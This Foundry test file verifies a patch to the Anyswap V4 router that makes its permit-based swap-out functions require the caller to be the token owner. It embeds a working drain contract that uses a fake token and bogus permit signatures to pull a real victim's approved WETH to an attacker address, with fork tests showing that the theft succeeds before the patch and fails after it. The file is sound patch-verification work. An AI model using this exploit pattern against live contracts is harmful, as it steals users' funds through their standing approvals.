// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Anyswap / Multichain V4 router (Jan 2022).
//
// The fix (patch/fix.diff): the three `*WithPermit` swap-out functions of
// AnyswapV4Router require `from == msg.sender`, so the router only ever pulls the
// caller's own underlying (the invariant of Multichain's later AnyswapV6Router,
// which removed these entry points). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/AnyswapV4Router.sol)
// compiled with the on-chain contract's exact compiler settings, immutables carried
// over; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-01-Anyswap_exp --match-path test/Anyswap_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
}

interface IRouter {
    function anySwapOutUnderlyingWithPermit(
        address from,
        address token,
        address to,
        uint256 amount,
        uint256 deadline,
        uint8 v,
        bytes32 r,
        bytes32 s,
        uint256 toChainID
    ) external;

    function anySwapOutExactTokensForTokensUnderlyingWithPermit(
        address from,
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline,
        uint8 v,
        bytes32 r,
        bytes32 s,
        uint256 toChainID
    ) external;

    function anySwapOutExactTokensForNativeUnderlyingWithPermit(
        address from,
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline,
        uint8 v,
        bytes32 r,
        bytes32 s,
        uint256 toChainID
    ) external;
}

address constant ROUTER_ADDR = 0x6b7a87899490EcE95443e979cA9485CBE7E71522;
address constant WETH_ADDR = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant VICTIM = 0x3Ee505bA316879d246a8fD2b3d7eE63b51B44FAB;
uint256 constant AMOUNT = 308_636_644_758_370_382_903;

/// The attack of test/Anyswap_exp.sol, as the Playground runs it
/// (scripts/poc-configs/synthetic/AnyswapDrain.sol): this contract is the fake `token`.
contract AnyswapDrain {
    address public immutable receiver;

    constructor(address _receiver) {
        receiver = _receiver;
    }

    function run() external {
        IRouter(ROUTER_ADDR).anySwapOutUnderlyingWithPermit(
            VICTIM,
            address(this),
            receiver,
            AMOUNT,
            100_000_000_000_000_000_000,
            0,
            bytes32(uint256(0x3078)),
            bytes32(uint256(0x3078)),
            56
        );
        IERC20Like(WETH_ADDR).transfer(receiver, AMOUNT);
    }

    function underlying() external pure returns (address) {
        return WETH_ADDR;
    }

    function depositVault(uint256, address) external pure returns (uint256) {
        return 1;
    }

    function burn(address, uint256) external pure returns (bool) {
        return true;
    }
}

/// Minimal honest anyToken (AnyswapV1ERC20 shape) for the functionality tests:
/// depositVault mints against underlying already received, burn is router-only.
contract HonestAnyToken {
    address public immutable underlying;
    address public immutable router;
    mapping(address => uint256) public balanceOf;
    uint256 public totalSupply;

    constructor(address _underlying, address _router) {
        underlying = _underlying;
        router = _router;
    }

    function depositVault(uint256 amount, address to) external returns (uint256) {
        require(msg.sender == router, "only router");
        require(IERC20Like(underlying).balanceOf(address(this)) >= totalSupply + amount, "not backed");
        balanceOf[to] += amount;
        totalSupply += amount;
        return amount;
    }

    function burn(address from, uint256 amount) external returns (bool) {
        require(msg.sender == router, "only router");
        balanceOf[from] -= amount;
        totalSupply -= amount;
        return true;
    }
}

contract AnyswapPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x6b7a87899490ece95443e979ca9485cbe7e71522.hex";
    address constant ATTACKER = 0x00000000000000000000000000000000DeaDBeef;
    IRouter constant ROUTER = IRouter(ROUTER_ADDR);
    IERC20Like constant WETH = IERC20Like(WETH_ADDR);

    event LogAnySwapOut(
        address indexed token, address indexed from, address indexed to, uint256 amount, uint256 fromChainID, uint256 toChainID
    );

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 14_037_236);
        vm.label(ROUTER_ADDR, "AnyswapV4Router");
        vm.label(WETH_ADDR, "WETH");
        vm.label(VICTIM, "Victim");
    }

    function _applyPatch() internal {
        vm.etch(ROUTER_ADDR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original router the attack moves the victim's WETH to the attacker.
    function test_vulnerable_drainsVictimWeth() public {
        uint256 victimBefore = WETH.balanceOf(VICTIM);
        assertEq(victimBefore, AMOUNT, "victim holds the drained amount");
        assertEq(WETH.allowance(VICTIM, ROUTER_ADDR), type(uint256).max, "standing MAX approval to the router");

        AnyswapDrain drain = new AnyswapDrain(ATTACKER);
        drain.run();

        emit log_named_decimal_uint("vulnerable: victim WETH after", WETH.balanceOf(VICTIM), 18);
        emit log_named_decimal_uint("vulnerable: attacker WETH after", WETH.balanceOf(ATTACKER), 18);
        assertEq(WETH.balanceOf(VICTIM), 0, "victim drained");
        assertEq(WETH.balanceOf(ATTACKER), AMOUNT, "attacker got the WETH");
    }

    /// The patched router: the same attack reverts and the victim keeps its WETH.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 victimBefore = WETH.balanceOf(VICTIM);
        uint256 attackerBefore = WETH.balanceOf(ATTACKER);

        AnyswapDrain drain = new AnyswapDrain(ATTACKER);
        vm.expectRevert(bytes("AnyswapV3Router: from is not sender"));
        drain.run();

        emit log_named_decimal_uint("patched: victim WETH after", WETH.balanceOf(VICTIM), 18);
        emit log_named_decimal_uint("patched: attacker WETH after", WETH.balanceOf(ATTACKER), 18);
        assertEq(WETH.balanceOf(VICTIM), victimBefore, "victim keeps its WETH");
        assertEq(WETH.balanceOf(ATTACKER), attackerBefore, "attacker gets nothing");
        assertEq(WETH.balanceOf(address(drain)), 0, "nothing reached the fake token");
    }

    /// The two path-based permit variants share the bug and are guarded the same way,
    /// even with an honest anyToken as path[0].
    function test_patched_pathPermitVariantsRejectThirdParty() public {
        _applyPatch();
        HonestAnyToken anyWeth = new HonestAnyToken(WETH_ADDR, ROUTER_ADDR);
        address[] memory path = new address[](2);
        path[0] = address(anyWeth);
        path[1] = WETH_ADDR;

        vm.expectRevert(bytes("AnyswapV3Router: from is not sender"));
        ROUTER.anySwapOutExactTokensForTokensUnderlyingWithPermit(
            VICTIM, AMOUNT, 0, path, ATTACKER, block.timestamp + 1 days, 0, bytes32(0), bytes32(0), 56
        );
        vm.expectRevert(bytes("AnyswapV3Router: from is not sender"));
        ROUTER.anySwapOutExactTokensForNativeUnderlyingWithPermit(
            VICTIM, AMOUNT, 0, path, ATTACKER, block.timestamp + 1 days, 0, bytes32(0), bytes32(0), 56
        );
        assertEq(WETH.balanceOf(VICTIM), AMOUNT, "victim keeps its WETH");
    }

    /// Honest use still works: the owner swaps out its own WETH through the permit
    /// entry point (from == msg.sender). The WETH moves into the anyToken, anyTokens are
    /// minted to and burned from the owner, and LogAnySwapOut is emitted for the bridge.
    function test_patched_ownerSwapOutWithPermitStillWorks() public {
        _applyPatch();
        HonestAnyToken anyWeth = new HonestAnyToken(WETH_ADDR, ROUTER_ADDR);
        uint256 amount = 10 ether;
        address bscRecipient = makeAddr("bscRecipient");

        vm.expectEmit(true, true, true, true, ROUTER_ADDR);
        emit LogAnySwapOut(address(anyWeth), VICTIM, bscRecipient, amount, block.chainid, 56);
        vm.prank(VICTIM);
        ROUTER.anySwapOutUnderlyingWithPermit(
            VICTIM, address(anyWeth), bscRecipient, amount, block.timestamp + 1 days, 0, bytes32(0), bytes32(0), 56
        );

        assertEq(WETH.balanceOf(VICTIM), AMOUNT - amount, "owner paid its own WETH");
        assertEq(WETH.balanceOf(address(anyWeth)), amount, "anyToken holds the underlying");
        assertEq(anyWeth.balanceOf(VICTIM), 0, "minted anyTokens were burned");
        assertEq(anyWeth.totalSupply(), 0, "burned for the cross-chain mint");
    }
}
